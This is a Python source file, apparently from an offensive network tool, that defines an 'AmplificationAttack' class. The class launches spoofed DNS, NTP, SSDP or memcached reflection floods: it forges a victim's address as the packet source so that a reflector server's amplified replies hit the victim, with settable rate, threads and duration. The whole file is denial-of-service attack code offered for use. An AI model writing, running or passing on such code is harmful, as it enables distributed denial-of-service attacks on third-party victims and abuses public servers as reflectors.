from typing import Any

import structlog

from attack.base import BaseAttacker
from engines.packet import make_job, resolve_ipv4, run_job
from engines.packet.runner import AMP_SERVICES

logger = structlog.get_logger(__name__)


class AmplificationAttack(BaseAttacker):
    name = "amplification"
    description = "Spoofed DNS/NTP/SSDP/memcached reflection using real protocol payloads"

    async def run(
        self,
        target: str = "",
        reflector_ip: str = "",
        reflector_port: int = 0,
        service: str = "dns",
        rate: int = 100,
        threads: int = 5,
        spoof_src: str = "",
        source_ip: str | None = None,
        batch: int = 0,
        max_packets: int = 0,
        duration: float = 0.0,
        qname: str = "",
        **kwargs: Any,
    ) -> None:
        service = service.lower()
        if service not in AMP_SERVICES:
            self.session.fail(f"unsupported reflection service: {service}")
            return
        if not reflector_ip:
            self.session.fail("amplification requires a reflector")
            return
        victim = spoof_src or source_ip or target
        if not victim:
            self.session.fail("amplification requires the victim address as the spoofed source")
            return
        job = make_job(
            vector=service,
            target_ip=resolve_ipv4(reflector_ip),
            port=reflector_port or AMP_SERVICES[service],
            rate=rate,
            workers=threads,
            batch=batch,
            spoof=True,
            source_ip=resolve_ipv4(victim),
            max_packets=max_packets,
            duration=duration,
            qname=qname,
        )
        await run_job(self.session, job)
